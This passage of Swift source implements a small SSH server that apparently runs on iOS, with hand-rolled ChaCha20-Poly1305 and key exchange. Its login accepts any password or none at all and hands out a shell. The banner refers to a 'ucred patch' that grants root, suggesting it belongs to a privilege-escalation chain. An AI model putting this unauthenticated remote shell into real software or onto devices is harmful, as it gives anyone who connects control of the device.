    private let hostSigningKey = Curve25519.Signing.PrivateKey()
    private var clientVersion: String = ""
    private var kexInitClient = Data()   // I_C: client KEXINIT payload (incl. msg byte)
    private var kexInitServer = Data()   // I_S: server KEXINIT payload (incl. msg byte)
    private var discardGuessedPacket = false
    private var seqSend: UInt64 = 0
    private var seqRecv: UInt64 = 0
    private var sendKey1 = Data()   // encrypts our payload (AEAD)
    private var sendKey2 = Data()   // encrypts our length field + keys tag
    private var recvKey1 = Data()   // decrypts client payload (AEAD)
    private var recvKey2 = Data()   // decrypts client length field + tag

    // Channel state (single session channel)
    private var clientChannel: UInt32 = 0
    private var channelOpen = false
    private var channelClosed = false
    private var sendWindow = 0
    private var outgoing = Data()
    private var shell: ShellLike?
    private var pendingInput = Data()
    private var closed = false

    var onEnd:  ((UUID) -> Void)?
    var onHit:  ((Int) -> Void)?
    var onRoot: (() -> Void)?

    init(conn: NWConnection, clientVersion: String,
         log: @escaping (String) -> Void) {
        self.conn = conn
        self.clientVersion = clientVersion
        self.log = log
        self.queue = DispatchQueue(label: "spby.ssh.session.\(id.uuidString)")
    }

    func cancel() { cleanup() }

    func start() {
        log("session: start() entered")
        conn.stateUpdateHandler = { [weak self] state in
            guard let self = self else { return }
            if case .failed = state { self.cleanup() }
            if case .cancelled = state { self.cleanup() }
        }
        conn.start(queue: queue)
        conn.send(content: Data(SSH.version.utf8) + Data([0x0D, 0x0A]),
                  completion: .contentProcessed { _ in })
        receive()
    }

    // MARK: receive / parse

    private func receive() {
        conn.receive(minimumIncompleteLength: 1, maximumLength: 65536) {
            [weak self] data, _, _, error in
            guard let self = self else { return }
            if let d = data, !d.isEmpty { self.buffer.append(d) }
            if error != nil { self.cleanup(); return }
            if !self.parse() { return }   // fatal — cleanup() already ran
            self.receive()
        }
    }

    private func parse() -> Bool {
        while true {
            switch phase {
            case .versionExchange:
                guard let idx = buffer.firstIndex(of: UInt8(ascii: "\n")) else {
                    return buffer.count < 4096
                }
                let line = String(decoding: buffer[..<idx], as: UTF8.self)
                buffer.removeFirst(idx + 1)
                let trimmed = line.trimmingCharacters(in: .whitespacesAndNewlines)
                guard trimmed.hasPrefix("SSH-") else { continue }   // junk line
                guard trimmed.hasPrefix("SSH-2") else {
                    log("client version \(trimmed) not SSH-2 — closing")
                    return false
                }
                clientVersion = trimmed
                phase = .inBand
                continue

            case .inBand:
                guard buffer.count >= 4 else { return true }
                var length: UInt32 = 0
                for b in buffer.prefix(4) { length = (length << 8) | UInt32(b) }
                guard length >= 12, length <= SSH.maxPacketLength else {
                    log("bad plaintext packet length \(length) — closing")
                    return false
                }
                guard buffer.count - 4 >= Int(length) else { return true }
                // NB: Data's startIndex advances after removeFirst on Darwin
                let start = buffer.startIndex
                let rest = buffer.subdata(in: (start + 4)..<(start + 4 + Int(length)))
                buffer.removeFirst(4 + Int(length))
                seqRecv &+= 1
                guard let payload = unpack(rest) else { return false }
                if !handle(payload) { return false }
                continue

            case .encrypted:
                guard buffer.count >= 4 else { return true }
                guard let length = decryptLength(Data(buffer.prefix(4))) else {
                    log("could not decrypt packet length — closing")
                    return false
                }
                guard length >= 12, length <= SSH.maxPacketLength else {
                    log("bad encrypted packet length \(length) — closing")
                    return false
                }
                guard buffer.count - 4 >= Int(length) else { return true }
                let lenCt = Data(buffer.prefix(4))
                let start = buffer.startIndex
                // chachapoly wire packet = lenCt(4) + ct(length) + tag(16);
                // decryptPayload wants ciphertext AND tag, so take length+16.
                guard buffer.count - 4 >= Int(length) + 16 else { return true }
                let rest = buffer.subdata(in: (start + 4)..<(start + 4 + Int(length) + 16))
                buffer.removeFirst(4 + Int(length) + 16)
                guard let plaintext = decryptPayload(rest, lenCt: lenCt),
                      let payload = unpack(plaintext) else { return false }
                seqRecv &+= 1
                if !handle(payload) { return false }
                continue
            }
        }
    }

    /// Strip the padding-length byte and trailing padding.
    private func unpack(_ rest: Data) -> Data? {
        guard rest.count > 1 else { return nil }
        let padLen = Int(rest[rest.startIndex])
        guard padLen >= 4, rest.count > padLen else { return nil }
        return rest.dropFirst().prefix(rest.count - 1 - padLen)
    }

    // MARK: message handling

    private func handle(_ payload: Data) -> Bool {
        var p = SSHBuffer(payload)
        do {
            log("recv msg \(payload.first.map(Int.init) ?? -1)")
            switch Int(try p.u8()) {
            case SSH.disconnect:
                cleanup()
                return false

            case SSH.ignore, SSH.unimplemented, SSH.debugMsg, SSH.extInfo:
                return true

            case SSH.serviceRequest:
                let service = try p.text()
                var reply = SSHPacket()
                reply.u8(UInt8(SSH.serviceAccept))
                reply.str(service)
                send(reply.data)
                return true

            case SSH.userauthRequest:
                _ = try p.text()                       // user name
                _ = try p.text()                       // service name
                let method = try p.text()
                // Honest debug auth: accept "none" and "password" without
                // verification (the banner says so); anything else fails.
                if method == "none" || method == "password" {
                    // Banner must arrive BEFORE success: once the client sees
                    // SUCCESS it switches to the connection-protocol dispatch
                    // table and no longer handles USERAUTH_BANNER (53).
                    sendBanner()
                    send(Data([UInt8(SSH.userauthSuccess)]))
                } else {
                    var fail = SSHPacket()
                    fail.u8(UInt8(SSH.userauthFailure))
                    fail.str(Data("none,password".utf8))
                    fail.u8(0)
                    send(fail.data)
                }
                return true

            case SSH.kexInit:
                return handleKexInit(payload)

            case SSH.kexdhInit:
                return handleKexdhInit(payload)

            case SSH.newKeys:
                // Switch to encrypted. Sequence numbers are NOT reset —
                // OpenSSH continues counting across NEWKEYS.
                phase = .encrypted
                return true

            case SSH.globalRequest:
                var req = SSHBuffer(payload)
                _ = try req.u8()
                _ = try req.text()
                let wantReply = try req.boolean()
                if wantReply {
                    send(Data([UInt8(SSH.requestFailure)]))
                }
                return true

            case SSH.channelOpen:
                return handleChannelOpen(payload)

            case SSH.channelRequest:
                return handleChannelRequest(payload)

            case SSH.channelData:
                guard try p.u32() == clientChannel else { return true }
                let data = try p.string()
                if let sh = shell, sh.isAlive {
                    sh.write(data)
                } else {
                    pendingInput.append(data)
                }
                return true

            case SSH.channelWindowAdjust:
                guard try p.u32() == clientChannel else { return true }
                let inc = Int(try p.u32())
                sendWindow += inc
                flushOutgoing()
                return true

            case SSH.channelEof:
                shell?.shutdownStdin()
                return true

            case SSH.channelClose:
                shell?.terminate()
                var reply = SSHPacket()
                reply.u8(UInt8(SSH.channelClose))
                reply.u32(clientChannel)
                send(reply.data)
                cleanup()
                return false

            default:
                return true
            }
        } catch {
            log("bad message (payload \(payload.count) bytes) — closing")
            cleanup()
            return false
        }
    }

    private func sendBanner() {
        // The honest part: report the REAL uid. This only says "root"
        // once stage C's ucred patch has actually landed for this process.
        let uid = getuid()
        var info = "SPBY debug shell on \(machineID) — uid=\(uid)"
        if uid == 0 {
            info += " (root — stage C's ucred patch is live)\n"
        } else {
            info += " (NOT root — stage C's ucred patch has not landed)\n"
        }
        info += "No public-key verification, no PTY. Not a security boundary.\n"
        var banner = SSHPacket()
        banner.u8(UInt8(SSH.userauthBanner))
        banner.str(info)
        banner.str("")
        send(banner.data)
    }

    /// True when the client's algorithm lists contain everything we offer.
    /// We only speak one of everything, so this decides negotiation.
    private func kexMatchesUs(_ lists: [String]) -> Bool {
        guard lists.count >= 10 else { return false }
        let kex = lists[0].split(separator: ",").map(String.init)
        let hostKeys = lists[1].split(separator: ",").map(String.init)
        let encS2C = lists[2].split(separator: ",").map(String.init)
        let encC2S = lists[3].split(separator: ",").map(String.init)
        return kex.contains(SSH.kexAlgo)
            && hostKeys.contains(SSH.hostKeyAlgo)
            && encS2C.contains(SSH.cipherAlgo)
            && encC2S.contains(SSH.cipherAlgo)
    }

    private func handleKexInit(_ payload: Data) -> Bool {
        var p = SSHBuffer(payload)
        _ = try? p.u8()                     // type
        p.skip(16)                          // cookie
        var lists = [String]()
        for _ in 0..<10 { lists.append((try? p.text()) ?? "") }
        let firstFollows = (try? p.boolean()) ?? false

        // RFC 4253 §7.1: if the client guessed a first packet with
        // algorithms that don't match ours, silently discard that guess
        // and wait for the client to restart the exchange.
        discardGuessedPacket = firstFollows && !kexMatchesUs(lists)

        var reply = SSHPacket()
        reply.u8(UInt8(SSH.kexInit))
        reply.raw(Data((0..<16).map { _ in UInt8.random(in: 0...255) }))  // cookie
        reply.str(SSH.kexAlgo)              // kex algorithms
        reply.str(SSH.hostKeyAlgo)           // host key algorithms
        reply.str(SSH.cipherAlgo)            // enc c2s
        reply.str(SSH.cipherAlgo)            // enc s2c
        reply.str(SSH.macAlgo)               // mac c2s
        reply.str(SSH.macAlgo)                // mac s2c
        reply.str("none")                    // compression c2s
        reply.str("none")                    // compression s2c
        reply.str("")                        // languages c2s
        reply.str("")                        // languages s2c
        reply.u8(0)                          // first packet follows
        reply.u32(0)
            // OpenSSH hashes KEXINIT payloads WITHOUT the SSH2_MSG_KEXINIT
            // msg-type byte (kex_prop2buf / kex_input_kexinit: kex->my starts
            // at the cookie, kex->peer is taken via sshpkt_ptr past the byte).
            kexInitClient = Data(payload.dropFirst())
            kexInitServer = Data(reply.data.dropFirst())

        send(reply.data)
        return true
    }

    private func handleKexdhInit(_ payload: Data) -> Bool {
        if discardGuessedPacket {
            discardGuessedPacket = false
            log("client KEX guess mismatched — discarding (RFC 4253 §7.1)")
            return true
        }
        var p = SSHBuffer(payload)
        _ = try? p.u8()
        guard var e = try? p.string(), e.count <= 32 else {
            cleanup()
            return false
        }
        while e.count < 32 { e.insert(0, at: 0) }

        let privateKey = Curve25519.KeyAgreement.PrivateKey()
        guard let clientPub = try? Curve25519.KeyAgreement.PublicKey(
                  rawRepresentation: e),
              let sharedSecret = try? privateKey.sharedSecretFromKeyAgreement(
                  with: clientPub) else {
            log("X25519 agreement failed — closing")
            cleanup()
            return false
        }
        let K = sharedSecret.withUnsafeBytes {
            Data(bytes: $0.baseAddress!, count: $0.count)
        }
        let f = privateKey.publicKey.rawRepresentation

        // Host key blob: string("ssh-ed25519") || string(32-byte public key)
        var hostKeyBlob = SSHPacket()
        hostKeyBlob.str(SSH.hostKeyAlgo)
        hostKeyBlob.str(hostSigningKey.publicKey.rawRepresentation)

        // Exchange hash (RFC 8731 §4 / kex_c25519_hash): H = SHA-256(V_C ||
        // V_S || I_C || I_S || K_S || Q_C || Q_S || K) — KEXINIT payloads
        // included; all strings except K, which is an mpint.
        var hIn = SSHPacket()
        hIn.str(clientVersion)
        hIn.str(SSH.version)
        // kexgen.c kex_gen_hash: KEXINIT payloads get a "fake header":
        // u32(len + 1) || SSH2_MSG_KEXINIT byte || kexinit body.
        hIn.u32(UInt32(kexInitClient.count + 1))
        hIn.u8(UInt8(SSH.kexInit))
        hIn.raw(kexInitClient)
        hIn.u32(UInt32(kexInitServer.count + 1))
        hIn.u8(UInt8(SSH.kexInit))
        hIn.raw(kexInitServer)
        hIn.str(hostKeyBlob.data)
        hIn.str(e)
        hIn.str(f)
        hIn.mpint(K)
        let H = Data(SHA256.hash(data: hIn.data))

        // kex_c25519.c kex_verify(): ssh-ed25519 signs H itself (H is already
        // the SHA-256 exchange digest) — no extra pre-hash.
        guard let signature = try? hostSigningKey.signature(for: H) else {
            log("ed25519 host signature failed — closing")
            cleanup()
            return false
        }
        var sigBlob = SSHPacket()
        sigBlob.str(SSH.hostKeyAlgo)
        sigBlob.str(Data(signature))

        var reply = SSHPacket()
        reply.u8(UInt8(SSH.kexdhReply))
        reply.str(hostKeyBlob.data)
        reply.str(f)                 // RFC 8731: Q_S is a string, not mpint
        reply.str(sigBlob.data)
        send(reply.data)

        // Derive keys (RFC 4253 §7.2, SHA-1 KDF). chacha20-poly1305@openssh.com
        // wants 64 bytes of cipher key per direction, no IV, no MAC key: the
        // first 32 bytes are key1 (payload AEAD), the next 32 are key2
        // (length cipher + Poly1305 tag).
        let s2c = kexDerive(K: K, H: H, letter: UInt8(ascii: "D"), length: 64)
        let c2s = kexDerive(K: K, H: H, letter: UInt8(ascii: "C"), length: 64)
        sendKey1 = Data(s2c.prefix(32))
        sendKey2 = Data(s2c.dropFirst(32).prefix(32))
        recvKey1 = Data(c2s.prefix(32))
        recvKey2 = Data(c2s.dropFirst(32).prefix(32))

        send(Data([UInt8(SSH.newKeys)]))
        // NB: sequence numbers are NOT reset after NEWKEYS — we do not
        // advertise kex-strict-s-v00@openssh.com, so non-strict counting
        // applies to both directions (seqRecv likewise keeps counting).
        return true
    }

    /// RFC 4253 §7.2 key derivation; OpenSSH kex.c derive_key(): K is hashed
    /// in bignum2/mpint encoding (u32 length ‖ canonicalized bytes), block
    /// expansion is K ‖ H ‖ K1 ‖ … ‍‖ Kn-1 ‖ letter ‖ session_id.
    private func kexDerive(K: Data, H: Data, letter: UInt8, length: Int) -> Data {
        var mpK = SSHPacket()
        mpK.mpint(K)
        var output = Data()
        var previous = Data()
        while output.count < length {
            var input = Data()
            input.append(mpK.data)
            input.append(H)
            input.append(previous)
            // letter + session id only go into the FIRST round (kex.c
            // derive_key); expansion rounds hash only K ‖ H ‖ digest-so-far.
            if output.isEmpty {
                input.append(letter)
                input.append(H)                 // session id == H (first KEX)
            }
            previous = Data(SHA256.hash(data: input))
            output.append(previous)
        }
        return output.prefix(length)
    }

    // MARK: channels

    private func handleChannelOpen(_ payload: Data) -> Bool {
        var p = SSHBuffer(payload)
        _ = try? p.u8()
        guard let type = try? p.text(), let chan = try? p.u32() else {
            cleanup()
            return false
        }
        if type != "session" {
            var fail = SSHPacket()
            fail.u8(UInt8(SSH.channelOpenFailure))
            fail.u32(chan)
            fail.u32(2)
            fail.str("only 'session' channels are supported")
            fail.str("")
            send(fail.data)
            return true
        }
        clientChannel = chan
        channelOpen = true
        channelClosed = false
        sendWindow = 2 * 1024 * 1024

        var reply = SSHPacket()
        reply.u8(UInt8(SSH.channelOpenConfirmation))
        reply.u32(clientChannel)     // recipient channel
        reply.u32(0)                 // our channel
        reply.u32(UInt32(sendWindow))
        reply.u32(32768)
        send(reply.data)
        return true
    }

    private func handleChannelRequest(_ payload: Data) -> Bool {
        var p = SSHBuffer(payload)
        _ = try? p.u8()
        guard let _ = try? p.u32(), let request = try? p.text(),
              let wantReply = try? p.boolean() else {
            cleanup()
            return false
        }
        func replySuccess(_ ok: Bool) {
            if !wantReply { return }
            var msg = SSHPacket()
            msg.u8(UInt8(ok ? SSH.channelSuccess : SSH.channelFailure))
            msg.u32(clientChannel)
            send(msg.data)
        }
        switch request {
        case "shell":
            replySuccess(true)
            spawnShell(command: nil)
        case "exec":
            let data = try? p.string()
            replySuccess(true)
            spawnShell(command: data.flatMap { String(data: $0, encoding: .utf8) })
        case "pty-req":
            // No PTY on iOS (no fork*()) — report failure; clients fall
            // back to no-pty mode.
            replySuccess(false)
        default:
            replySuccess(false)
        }
        return true
    }

    private func spawnShell(command: String?) {
        let shell = ShellProcess()
        shell.onData = { [weak self] data in
            guard let self = self else { return }
            self.queue.async { self.enqueueOutgoing(data) }
        }
        shell.onExit = { [weak self] status in
            guard let self = self else { return }
            self.queue.async { self.shellExited(status: status) }
        }
        do {
            try shell.spawn(command: command)
            self.shell = shell
            // If the client typed ahead, deliver it now.
            if !pendingInput.isEmpty {
                shell.write(pendingInput)
                pendingInput = Data()
            }
        } catch {
            // iOS: the container sandbox denies posix_spawn of platform
            // binaries (EPERM). Fall back to the in-process interpreter so
            // the channel stays usable until stage C restores exec.
            log("shell spawn failed (\(error)) — falling back to built-in interpreter")
            let builtin = BuiltinShell()
            builtin.onData = { [weak self] data in
                guard let self = self else { return }
                self.queue.async { self.enqueueOutgoing(data) }
            }
            builtin.onExit = { [weak self] status in
                guard let self = self else { return }
                self.queue.async { self.shellExited(status: status) }
            }
            builtin.onHit  = self.onHit
            builtin.onRoot = self.onRoot
            if channelOpen {
                var msg = SSHPacket()
                msg.u8(UInt8(SSH.channelData))
                msg.u32(clientChannel)
                msg.str(Data("[spby] /bin/sh unavailable (posix_spawn EPERM) — built-in interpreter active\n".utf8))
                send(msg.data)
            }
            builtin.run(command: command)
            self.shell = builtin
            if !pendingInput.isEmpty {
                builtin.write(pendingInput)
                pendingInput = Data()
            }
        }
    }

    private func shellExited(status: Int32) {
        guard !channelClosed else { cleanup(); return }
        channelClosed = true
        var eof = SSHPacket()
        eof.u8(UInt8(SSH.channelEof))
        eof.u32(clientChannel)
        send(eof.data)

        var exit = SSHPacket()
        exit.u8(UInt8(SSH.channelRequest))
        exit.u32(clientChannel)
        exit.str("exit-status")
        exit.u8(0)
        exit.u32(UInt32(status))
        send(exit.data)

        var close = SSHPacket()
        close.u8(UInt8(SSH.channelClose))
        close.u32(clientChannel)
        send(close.data)
        // Give the queued EOF/exit-status/CLOSE writes time to flush before
        // cancelling the connection; the client otherwise sees a bare TCP FIN
        // ("closed by remote host") instead of a clean channel teardown.
        queue.asyncAfter(deadline: .now() + 0.3) { [weak self] in self?.cleanup() }
    }

    // Outgoing data with SSH window accounting (single channel)
    private func enqueueOutgoing(_ data: Data) {
        guard channelOpen else { return }
        outgoing.append(data)
        flushOutgoing()
    }

    private func flushOutgoing() {
        while !outgoing.isEmpty && sendWindow > 0 {
            let n = min(outgoing.count, sendWindow, 32768)
            var packet = SSHPacket()
            packet.u8(UInt8(SSH.channelData))
            packet.u32(clientChannel)
            packet.str(outgoing.prefix(n))
            outgoing.removeFirst(n)
            sendWindow -= n
            send(packet.data)
        }
    }

    // MARK: crypto

    /// OpenSSH chachapoly nonce layout: 4 zero bytes || 8-byte BE sequence
    /// number (seq is NOT reset after NEWKEYS — it continues counting).
    private func nonceBytes(seq: UInt64) -> Data {
        var d = Data(count: 4)
        for i in 0..<8 {
            d.append(UInt8(truncatingIfNeeded: seq >> (8 * (7 - i))))
        }
        return d
    }

    /// Raw ChaCha20 keystream block (RFC 8439). Needed for the encrypted
    /// length field: OpenSSH XORs it with the ChaCha20 block at counter 0,
    /// but CryptoKit's ChaChaPoly only exposes ciphertext from counter 1.
    /// Verified against CryptoKit ground truth (20/20 counter-1 keystreams)
    /// and RFC 8439 §2.4.2 test vector.
    private func chacha20Block(key: Data, nonce: Data, counter: UInt32) -> Data {
        var st: [UInt32] = [0x61707865, 0x3320646e, 0x79622d32, 0x6b206574]
        for i in 0..<8 {
            let j = i * 4
            st.append(UInt32(key[j]) | UInt32(key[j + 1]) << 8
                | UInt32(key[j + 2]) << 16 | UInt32(key[j + 3]) << 24)
        }
        st.append(counter)
        for i in 0..<3 {
            let j = i * 4
            st.append(UInt32(nonce[j]) | UInt32(nonce[j + 1]) << 8
                | UInt32(nonce[j + 2]) << 16 | UInt32(nonce[j + 3]) << 24)
        }
        var x = st
        func rotl(_ v: UInt32, _ n: UInt32) -> UInt32 { (v << n) | (v >> (32 - n)) }
        func qr(_ a: Int, _ b: Int, _ c: Int, _ d: Int) {
            x[a] &+= x[b]; x[d] ^= x[a]; x[d] = rotl(x[d], 16)
            x[c] &+= x[d]; x[b] ^= x[c]; x[b] = rotl(x[b], 12)
            x[a] &+= x[b]; x[d] ^= x[a]; x[d] = rotl(x[d], 8)
            x[c] &+= x[d]; x[b] ^= x[c]; x[b] = rotl(x[b], 7)
        }
        for _ in 0..<10 {
            qr(0, 4, 8, 12); qr(1, 5, 9, 13); qr(2, 6, 10, 14); qr(3, 7, 11, 15)
            qr(0, 5, 10, 15); qr(1, 6, 11, 12); qr(2, 7, 8, 13); qr(3, 4, 9, 14)
        }
        var out = Data()
        for i in 0..<16 {
            let v = x[i] &+ st[i]
            out.append(UInt8(v & 0xFF))
            out.append(UInt8((v >> 8) & 0xFF))
            out.append(UInt8((v >> 16) & 0xFF))
            out.append(UInt8((v >> 24) & 0xFF))
        }
        return out
    }

    /// Decrypt the encrypted length field: it is pure ChaCha20(key2, nonce)
    /// keystream XORed over the 4-byte BE length (no AEAD tag of its own).
    /// OpenSSH XORs with the keystream at counter 0 — that block is the
    /// Poly1305 one-time key, i.e. the *tag* CryptoKit produces when sealing
    /// an empty plaintext (RFC 8439 reserves counter 0 for the poly key and
    /// starts ciphertext at counter 1).
    private func decryptLength(_ lenCt: Data) -> UInt32? {
        guard recvKey2.count == 32, lenCt.count == 4 else { return nil }
        let ks = chacha20Block(key: recvKey2, nonce: nonceBytes(seq: seqRecv), counter: 0)
        var length: UInt32 = 0
        for i in 0..<4 {
            length = (length << 8)
                | UInt32(ks[i] ^ lenCt[i])
        }
        return length
    }

    // MARK: crypto helpers

    private func constantTimeEqual(_ a: Data, _ b: Data) -> Bool {
        guard a.count == b.count else { return false }
        var d: UInt8 = 0
        for (x, y) in zip(a, b) { d |= x ^ y }
        return d == 0
    }

    /// Raw ChaCha20 keystream (counter blocks `counter`, `counter+1`, …) XORed
    /// over `data` — OpenSSH-style encryption without CryptoKit's RFC 8439
    /// AEAD framing.
    private func chachaXor(_ key: Data, nonce: Data, counter: UInt32, data: Data) -> Data {
        var out = Data(capacity: data.count)
        var ctr = counter
        var i = data.startIndex
        while i < data.endIndex {
            let ks = chacha20Block(key: key, nonce: nonce, counter: ctr)
            ctr &+= 1
            for k in 0..<64 where i < data.endIndex {
                out.append(data[i] ^ ks[ks.startIndex + k])
                i = data.index(after: i)
            }
        }
        return out
    }

    /// Poly1305 one-time authenticator (poly1305-donna-32). key = 32 bytes:
    /// r = key[0..<16] clamped, s = key[16..<32]. Verified against the
    /// RFC 8439 §2.5.2 test vector.
    private func poly1305(_ msg: Data, key: Data) -> Data {
        func le32(_ d: Data, _ off: Int) -> UInt32 {
            let s = d.startIndex + off
            return UInt32(d[s]) | UInt32(d[s + 1]) << 8
                | UInt32(d[s + 2]) << 16 | UInt32(d[s + 3]) << 24
        }
        let t0 = le32(key, 0), t1 = le32(key, 4), t2 = le32(key, 8), t3 = le32(key, 12)
        let r0: UInt32 = t0 & 0x3ffffff
        let r1: UInt32 = ((t0 >> 26) | (t1 << 6)) & 0x3ffff03
        let r2: UInt32 = ((t1 >> 20) | (t2 << 12)) & 0x3ffc0ff
        let r3: UInt32 = ((t2 >> 14) | (t3 << 18)) & 0x3f03fff
        let r4: UInt32 = (t3 >> 8) & 0x00fffff
        let s1 = r1 &* 5, s2 = r2 &* 5, s3 = r3 &* 5, s4 = r4 &* 5
        var h0: UInt32 = 0, h1: UInt32 = 0, h2: UInt32 = 0, h3: UInt32 = 0, h4: UInt32 = 0
        let n = msg.count

        func mul() {
            let d0 = UInt64(h0) * UInt64(r0) + UInt64(h1) * UInt64(s4)
                + UInt64(h2) * UInt64(s3) + UInt64(h3) * UInt64(s2) + UInt64(h4) * UInt64(s1)
            let d1 = UInt64(h0) * UInt64(r1) + UInt64(h1) * UInt64(r0)
                + UInt64(h2) * UInt64(s4) + UInt64(h3) * UInt64(s3) + UInt64(h4) * UInt64(s2)
            let d2 = UInt64(h0) * UInt64(r2) + UInt64(h1) * UInt64(r1)
                + UInt64(h2) * UInt64(r0) + UInt64(h3) * UInt64(s4) + UInt64(h4) * UInt64(s3)
            let d3 = UInt64(h0) * UInt64(r3) + UInt64(h1) * UInt64(r2)
                + UInt64(h2) * UInt64(r1) + UInt64(h3) * UInt64(r0) + UInt64(h4) * UInt64(s4)
            let d4 = UInt64(h0) * UInt64(r4) + UInt64(h1) * UInt64(r3)
                + UInt64(h2) * UInt64(r2) + UInt64(h3) * UInt64(r1) + UInt64(h4) * UInt64(r0)
            var c = d0 >> 26; h0 = UInt32(truncatingIfNeeded: d0 & 0x3ffffff)
            let e1 = d1 + c; c = e1 >> 26; h1 = UInt32(truncatingIfNeeded: e1 & 0x3ffffff)
            let e2 = d2 + c; c = e2 >> 26; h2 = UInt32(truncatingIfNeeded: e2 & 0x3ffffff)
            let e3 = d3 + c; c = e3 >> 26; h3 = UInt32(truncatingIfNeeded: e3 & 0x3ffffff)
            let e4 = d4 + c; c = e4 >> 26; h4 = UInt32(truncatingIfNeeded: e4 & 0x3ffffff)
            h0 &+= UInt32(truncatingIfNeeded: c) &* 5
            let c32 = h0 >> 26; h0 &= 0x3ffffff
            h1 &+= c32
        }

        func absorb(_ b: [UInt8], _ full: Bool) {
            func bl32(_ o: Int) -> UInt32 {
                UInt32(b[o]) | UInt32(b[o + 1]) << 8 | UInt32(b[o + 2]) << 16 | UInt32(b[o + 3]) << 24
            }
            let u0 = bl32(0), u1 = bl32(4), u2 = bl32(8), u3 = bl32(12)
            h0 &+= u0 & 0x3ffffff
            h1 &+= ((u0 >> 26) | (u1 << 6)) & 0x3ffffff
            h2 &+= ((u1 >> 20) | (u2 << 12)) & 0x3ffffff
            h3 &+= ((u2 >> 14) | (u3 << 18)) & 0x3ffffff
            h4 &+= (u3 >> 8) | (full ? (1 << 24) : 0)
            mul()
        }

        var off = 0
        while n - off >= 16 {
            var b = [UInt8](repeating: 0, count: 16)
            for k in 0..<16 { b[k] = msg[msg.startIndex + off + k] }
            absorb(b, true)
            off += 16
        }
        if n - off > 0 {
            var b = [UInt8](repeating: 0, count: 16)
            for k in 0..<(n - off) { b[k] = msg[msg.startIndex + off + k] }
            b[n - off] = 1
            absorb(b, false)
        }

        // final carry
        var c = h1 >> 26; h1 &= 0x3ffffff
        h2 &+= c; c = h2 >> 26; h2 &= 0x3ffffff
        h3 &+= c; c = h3 >> 26; h3 &= 0x3ffffff
        h4 &+= c; c = h4 >> 26; h4 &= 0x3ffffff
        h0 &+= c &* 5; c = h0 >> 26; h0 &= 0x3ffffff
        h1 &+= c

        // compute h + -p; select h if h < p else h - p
        var g0 = UInt64(h0) + 5; var gc = g0 >> 26; g0 &= 0x3ffffff
        var g1 = UInt64(h1) + gc; gc = g1 >> 26; g1 &= 0x3ffffff
        var g2 = UInt64(h2) + gc; gc = g2 >> 26; g2 &= 0x3ffffff
        var g3 = UInt64(h3) + gc; gc = g3 >> 26; g3 &= 0x3ffffff
        let g4 = UInt64(h4) &+ gc &- (1 << 26)
        let mask: UInt64 = (g4 >> 63) == 1 ? 0 : UInt64.max   // g4 wrapped ⇒ h < p ⇒ keep h
        g0 &= mask; g1 &= mask; g2 &= mask; g3 &= mask
        let nmask = ~mask
        h0 = UInt32(truncatingIfNeeded: (UInt64(h0) & nmask) | g0)
        h1 = UInt32(truncatingIfNeeded: (UInt64(h1) & nmask) | g1)
        h2 = UInt32(truncatingIfNeeded: (UInt64(h2) & nmask) | g2)
        h3 = UInt32(truncatingIfNeeded: (UInt64(h3) & nmask) | g3)
        h4 = UInt32(truncatingIfNeeded: (UInt64(h4) & nmask) | (g4 & mask))

        // h %= 2^130-5 (selection above) → repack 26-bit limbs into four
        // 32-bit words mod 2^128, then add s with plain 32-bit wraps (donna).
        let w0 = (h0 | (h1 << 26)) & 0xffffffff
        let w1 = ((h1 >> 6) | (h2 << 20)) & 0xffffffff
        let w2 = ((h2 >> 12) | (h3 << 14)) & 0xffffffff
        let w3 = ((h3 >> 18) | (h4 << 8)) & 0xffffffff
        var f = UInt64(w0) &+ UInt64(le32(key, 16))
        let f0 = UInt32(truncatingIfNeeded: f); f >>= 32
        f &+= UInt64(w1) &+ UInt64(le32(key, 20))
        let f1 = UInt32(truncatingIfNeeded: f); f >>= 32
        f &+= UInt64(w2) &+ UInt64(le32(key, 24))
        let f2 = UInt32(truncatingIfNeeded: f); f >>= 32
        f &+= UInt64(w3) &+ UInt64(le32(key, 28))
        let f3 = UInt32(truncatingIfNeeded: f)

        var out = Data(count: 16)
        for (k, word) in [f0, f1, f2, f3].enumerated() {
            for b in 0..<4 {
                out[out.startIndex + k * 4 + b] = UInt8((word >> (8 * UInt32(b))) & 0xFF)
            }
        }
        return out
    }

    /// OpenSSH chachapoly is NOT RFC 8439 AEAD (cipher-chachapoly.c):
    /// tag = Poly1305(key = ChaCha20(key1, nonce, counter 0)[0..32],
    ///                msg = encryptedLength(4) ‖ ciphertext) — raw concat,
    /// no padding/length trailer. Payload ct = keystream from counter 1.
    private func decryptPayload(_ ctAndTag: Data, lenCt: Data) -> Data? {
        guard recvKey1.count == 32, ctAndTag.count > 16 else {
            return nil
        }
        let ct = ctAndTag.prefix(ctAndTag.count - 16)
        let tag = ctAndTag.suffix(16)
        let polyKey = chacha20Block(key: recvKey1, nonce: nonceBytes(seq: seqRecv), counter: 0).prefix(32)
        let expected = poly1305(lenCt + ct, key: polyKey)
        guard constantTimeEqual(expected, tag) else {
            return nil
        }
        return chachaXor(recvKey1, nonce: nonceBytes(seq: seqRecv), counter: 1, data: ct)
    }

    private func send(_ payload: Data) {
        // Padding: RFC 4253 §6 requires ≥ 4 pad bytes; the client's packet.c
        // additionally demands (AEAD, block 8):  packlen % 8 == 0, while for
        // the unencrypted phase (block-cipher path) it wants
        // (4 + packlen) % 8 == 0. Align per phase.
        var padLen: Int
        if phase == .encrypted {
            padLen = 8 - ((1 + payload.count) % 8)
            if padLen < 4 { padLen += 8 }
        } else {
            padLen = 16 - ((4 + 1 + payload.count) % 16)
            if padLen < 4 { padLen += 16 }
        }
        let packetLen = 1 + payload.count + padLen
        var plain = Data([UInt8(padLen)])
        plain.append(payload)
        plain.append(Data(count: padLen))

        if phase == .encrypted {
            do {
                _ = try ChaChaPoly.Nonce(data: nonceBytes(seq: seqSend))
                // packet_length excludes the tag (RFC 4253 §6); the 4-byte
                // length field itself is encrypted with key2, counter 0.
                let lenPt = Data([(UInt32(packetLen) >> 24) & 0xFF, (UInt32(packetLen) >> 16) & 0xFF,
                                  (UInt32(packetLen) >> 8) & 0xFF, UInt32(packetLen) & 0xFF]
                    .map { UInt8($0) })
                let ks = chacha20Block(key: sendKey2, nonce: nonceBytes(seq: seqSend), counter: 0)
                var lenCt = Data()
                for i in 0..<4 {
                    lenCt.append(lenPt[i] ^ ks[ks.startIndex + i])
                }
                let ct = chachaXor(sendKey1, nonce: nonceBytes(seq: seqSend), counter: 1, data: plain)
                let polyKey = chacha20Block(key: sendKey1, nonce: nonceBytes(seq: seqSend), counter: 0).prefix(32)
                let tag = poly1305(lenCt + ct, key: polyKey)
                var out = lenCt
